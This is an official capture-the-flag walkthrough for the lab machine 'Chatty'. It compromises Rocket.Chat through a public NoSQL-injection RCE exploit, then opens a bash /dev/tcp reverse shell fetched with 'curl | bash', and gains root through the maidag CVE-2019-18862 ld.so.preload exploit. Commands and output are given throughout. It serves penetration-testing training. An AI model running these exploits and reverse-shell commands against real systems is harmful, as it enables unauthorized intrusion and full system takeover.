# Exploitation Guide for Chatty (Official Walkthrough)

## Summary

In this walkthrough, we will gain a foothold by exploiting a vulnerability in Rocket Chat and then elevate our privilege by leveraging a vulnerability in maidag.

---

## Enumeration

### Nmap

We start by looking for open ports by running an nmap scan.

```
┌──(kali㉿kali)-[~]
└─$ sudo nmap 192.168.120.237       
Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-27 15:18 EDT
Nmap scan report for 192.168.120.237
Host is up (0.037s latency).
Not shown: 998 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
```

We find that TCP ports 22 and 3000 are open. There is a good chance that SSH is running on port 22. Port 3000 seems more interesting. Running nmap again, let's see if we can find out what service this is.

```
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV -sC -p 3000 192.168.120.237
Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-27 15:21 EDT
Nmap scan report for 192.168.120.237
Host is up (0.029s latency).

PORT     STATE SERVICE VERSION
3000/tcp open  ppp?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     X-XSS-Protection: 1
|     X-Content-Type-Options: nosniff
|     X-Frame-Options: sameorigin
|     X-Instance-ID: bvSjBzAWn4aLpDsqw
|     Content-Type: text/html; charset=utf-8
|     Vary: Accept-Encoding
|     Date: Fri, 27 Aug 2021 19:21:25 GMT
|     Connection: close
|     <!DOCTYPE html>
|     <html>
|     <head>
...
```

The server responds to GET requests, so it appears to be a webserver. Opening up `http://192.168.120.237:3000` in the browser shows a login screen for rocket.chat, and it looks like we are able to register a new account. We'll hold off on that for now.

---

## Exploitation

### Rocket Chat Remote Code Execution

Next, let's see if we can find an exploit for Rocket Chat using searchsploit. We'll start by updating our local exploit database.

```
┌──(kali㉿kali)-[~]
└─$ searchsploit -u
...

┌──(kali㉿kali)-[~]
└─$ searchsploit rocket chat
---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
Rocket.Chat 2.1.0 - Cross-Site Scripting      | linux/webapps/47537.txt
Rocket.Chat 3.12.1 - NoSQL Injection to RCE ( | linux/webapps/49960.py
Rocket.Chat 3.12.1 - NoSQL Injection to RCE ( | linux/webapps/50108.py
---------------------------------------------- ---------------------------------
Shellcodes: No Results
```

The first exploit targets a cross-site scripting vulnerability, which is not very useful to us. The second appears to be more in line with what we are trying to achieve, but the third looks like it may be a revised version of the second.

We don't know what version of Rocket Chat is running, but since there are not a lot of other options, we will give one of these exploits a shot. Let's grab a copy of the third entry and take a look at the contents.

```
┌──(kali㉿kali)-[~]
└─$ searchsploit -m 50108   
  Exploit: Rocket.Chat 3.12.1 - NoSQL Injection to RCE (Unauthenticated) (2)
      URL: https://www.exploit-db.com/exploits/50108
     Path: /usr/share/exploitdb/exploits/linux/webapps/50108.py
File Type: ASCII text, with very long lines, with CRLF line terminators

Copied to: /home/kali/50108.py
```

The import section near the top of the file includes some python libraries, some of which might not come installed on kali so let's get those installed.

```python
#!/usr/bin/python

import requests
import string
import time
import hashlib
import json
import oathtool
import argparse
...
```

All of those should be available already except for oathtool. Let's install it with pip3.

```
┌──(kali㉿kali)-[~]
└─$ pip3 install oathtool
Collecting oathtool
  Using cached oathtool-2.3.0-py3-none-any.whl (5.3 kB)
Collecting autocommand
  Using cached autocommand-2.2.1-py3-none-any.whl (22 kB)
Collecting path
  Using cached path-16.2.0-py3-none-any.whl (21 kB)
Installing collected packages: path, autocommand, oathtool
  WARNING: The script oathtool is installed in '/home/kali/.local/bin' which is not on PATH.
  Consider adding this directory to PATH or, if you prefer to suppress this warning, use --no-warn-script-location.
Successfully installed autocommand-2.2.1 oathtool-2.3.0 path-16.2.0
```

Reading over the exploit, we discover that this script attempts to gain access to a low privilege account before using that account to gain access to an admin account. We will need an email for a low privilege user and the admin user. Since we can register new accounts, we can skip the first half of the exploit script. Near the bottom of the script we can modify the code to save us some time.

```python
162: # Getting Low Priv user
163: #print(f"[+] Resetting {lowprivmail} password")
164: ## Sending Reset Mail
165: #forgotpassword(lowprivmail,target)
166: 
167: ## Getting reset token through blind nosql injection
168: #token = resettoken(target)
169: 
170: ## Changing Password
171: #changingpassword(target,token)
172: 
173: 
174: # Privilege Escalation to admin
175: ## Getting secret for 2fa
176: secret = twofactor(target,lowprivmail)
177: 
178: 
179: ## Sending Reset mail
180: print(f"[+] Resetting {adminmail} password")
181: forgotpassword(adminmail,target)
182: 
183: ## Getting admin reset token through nosql injection authenticated
184: token = admin_token(target,lowprivmail)
185: 
186: 
187: ## Resetting Password
188: code = oathtool.generate_otp(secret)
189: changingadminpassword(target,token,code)
190: 
191: ## Authenticating and triggering rce
192: 
193: while True:
194:     cmd = input("CMD:> ")
195:     code = oathtool.generate_otp(secret)
196:     rce(target,code,cmd)
```

Everything between lines 163 - 171 can be commented out if we register a new user with the password this exploit sets when it cracks the password reset token.

Let's register a new user through the browser with the name kali, the email kali@kali.local, and the password from the exploit `P@$$w0rd!1234`.

Once that user has been added, and we are logged in, we'll navigate to the #general channel and notice that there is a message from the admin user with the admin email address admin@chatty.offsec.

![Admin Welcome Message](PG_Practice_81_image_1.png)

We now have everything we need to attempt this exploit. Let's run it.

```
┌──(kali㉿kali)-[~]
└─$ python3 50108.py     
usage: 50108.py [-h] -u U -a A -t T
50108.py: error: the following arguments are required: -u, -a, -t

┌──(kali㉿kali)-[~]
└─$ python3 50108.py -u "kali@kali.local" -a "admin@chatty.offsec" -t "http://192.168.120.237:3000" 
[+] Resetting kali@kali.local password
[+] Succesfully authenticated as kali@kali.local
Got the code for 2fa: GJLFCKKOOBCVOYSCOJYHCUZ7NAUSUMKYEZAF43RVJ5KC62JYGVYA
[+] Resetting admin@chatty.offsec password
[+] Password Reset Email Sent
[+] Succesfully authenticated as kali@kali.local
Got the reset token: Uzh7MppZU2oaIBpF67kQFBn1Z6cEW9sPFT5SzhN8gzs
[+] Admin password changed !
CMD:> whoami
[+] Succesfully authenticated as administrator
{"success":false}
CMD:> 
```

We now have the ability to execute commands on the target system, but we can't see their output. We can use this to establish a reverse shell.

### Reverse Shell

Let's create a file on our kali box named shell.sh with a standard bash reverse shell payload.

```
┌──(kali㉿kali)-[~]
└─$ cat shell.sh 
bash -c 'bash -i >& /dev/tcp/192.168.118.14/4444 0>&1'
```

We can host this file with a python webserver like so:

```
┌──(kali㉿kali)-[~]
└─$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
...
```

Next, we'll start a listener for our reverse shell connection.

```
┌──(kali㉿kali)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
...
```

Finally, we'll send the command through our exploit to instruct the server to download our shell.sh and pipe it into bash.

```
CMD:> curl http://192.168.120.14/shell.sh | bash
[+] Succesfully authenticated as administrator
{"success":false}
CMD:> 
```

Checking back on our listener, we should see that a connection has been established.

```
┌──(kali㉿kali)-[~]
└─$ nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.118.14] from (UNKNOWN) [192.168.120.237] 53998
bash: cannot set terminal process group (792): Inappropriate ioctl for device
bash: no job control in this shell
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ id
id
uid=1000(rocketchat) gid=1000(rocketchat) groups=1000(rocketchat)
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ whoami
whoami
rocketchat
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ 
```

Nice, we now have a shell as the user rocketchat.

---

## Escalation

### SUID Enumeration

Let's start by searching the system for binaries with the SUID bit set.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ find / -perm -4000 2>/dev/null
...
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/bin/chfn
/usr/bin/umount
/usr/bin/mount
/usr/bin/sudo
/usr/bin/pkexec
/usr/bin/passwd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/fusermount
/usr/bin/gpasswd
/usr/bin/at
/usr/bin/chsh
/usr/local/sbin/maidag
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ 
```

The last result stands out because it's in `/usr/local/sbin/`. maidag is a mail delivery agent and a part of GNU mailutils. We can check what version we are working with by passing it the `--version` flag.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ maidag --version
maidag (GNU Mailutils) 3.7
Copyright (C) 2007-2019 Free Software Foundation, inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
```

A quick web search tells us that maidag 3.7 has a local privilege escalation vulnerability, CVE-2019-18862. We can leverage this vulnerability in order to elevate our access on the target.

Let's download the exploit.ldpreload.sh file from the repository to our working directory.

```
┌──(kali㉿kali)-[~]
└─$ wget https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-18862/exploit.ldpreload.sh
--2021-08-31 14:21:31--  https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-18862/exploit.ldpreload.sh
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... 185.199.110.133, 185.199.109.133, 185.199.111.133, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|185.199.110.133|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 6774 (6.6K) [text/plain]
Saving to: 'exploit.ldpreload.sh'

exploit.ldpreload.sh          100%[=================================================>]   6.62K  --.-KB/s    in 0.002s  

2021-08-31 14:21:31 (4.29 MB/s) - 'exploit.ldpreload.sh' saved [6774/6774]
```

Looking over the exploit, we find that this script will compile a couple of simple binaries that when executed by root, will create a sh binary for us in `/var/tmp` with SUID set. The exploit will use maidag to write to `/etc/ld.so.preload`, and then we must cause a privileged execution to run our additions to ld.so.preload. The script will attempt to spam TCP connections to Postfix to accomplish this as seen here:

> If the system has postfix installed, we can trigger privileged execution to occur in /var/spool/postfix by spamming TCP connections to the listening postfix service. This may also work with other network services.

We don't have Postfix running on this target, so this probably won't cause a privileged execution. The second sentence above, however, indicates that SSH (another network service) may be usable for the same effect.

### Maidag Local Privilege Escalation

Let's host this exploit by using a python webserver again.

```
┌──(kali㉿kali)-[~]
└─$ sudo python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
...
```

Then, we'll download it to the target using our reverse shell connection and give it executable permissions.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ wget http://192.168.118.14/exploit.ldpreload.sh -O /tmp/exploit.ldpreload.sh
--2021-08-31 18:23:19--  http://192.168.118.14/exploit.ldpreload.sh
Connecting to 192.168.118.14:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 6774 (6.6K) [text/x-sh]
Saving to: '/tmp/exploit.ldpreload.sh'

     0K ......                                                100%  624K=0.01s

2021-08-31 18:23:19 (624 KB/s) - '/tmp/exploit.ldpreload.sh' saved [6774/6774]

rocketchat@chatty:/opt/Rocket.Chat/programs/server$ chmod +x /tmp/exploit.ldpreload.sh
```

Let's run this script and see what happens.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ /tmp/exploit.ldpreload.sh
[+] /usr/local/sbin/maidag is set-uid
[*] Compiling...
[*] Writing stub to /tmp/stub ...
[*] Adding /tmp/libmaidag.so to /etc/ld.so.preload...
-rw------- 1 root rocketchat 70 Aug 31 18:51 /etc/ld.so.preload
[*] Wait for your shell to be set-uid root: /var/tmp/sh
[*] Spamming TCP connections to 127.0.0.1:25 ...
[-] Failed. You'll have to wait for root to execute something
[!] Remember to cleanup /tmp/libmaidag.so when done
rocketchat@chatty:/opt/Rocket.Chat/programs/server$
```

If we check the contents of `/var/tmp` now, we will find a new sh binary, but it's owned by rocketchat and doesn't have SUID.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ ls -al /var/tmp/sh
-rwxr-xr-x 1 rocketchat rocketchat 16792 Aug 31 18:51 /var/tmp/sh
```

Let's attempt to cause a privileged execution by trying to SSH to the target as rocketchat.

```
┌──(kali㉿kali)-[~]
└─$ ssh rocketchat@192.168.120.237        
The authenticity of host '192.168.120.237 (192.168.120.237)' can't be established.
ECDSA key fingerprint is SHA256:b8kEbLgPOJQUid4sdWv2g7ZMK1K1VKUKKFwx6ysCoCw.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.120.237' (ECDSA) to the list of known hosts.
rocketchat@192.168.120.237's password: 
Permission denied, please try again.
rocketchat@192.168.120.237's password: 
Permission denied, please try again.
rocketchat@192.168.120.237's password: 
rocketchat@192.168.120.237: Permission denied (publickey,password).
```

We don't know this user's password, and our authentication attempts will fail, but that doesn't matter. Let's check on our new sh binary in `/var/tmp` again.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ ls -al /var/tmp/sh
-rwsr-xr-x 1 root root 16792 Aug 31 18:51 /var/tmp/sh
```

Success! The file is now owned by root and has the SUID bit set. Let's go ahead and execute it.

```
rocketchat@chatty:/opt/Rocket.Chat/programs/server$ /var/tmp/sh
# id
uid=0(root) gid=0(root) groups=0(root),1000(rocketchat)
# whoami
root
```

We now have root access on the target!
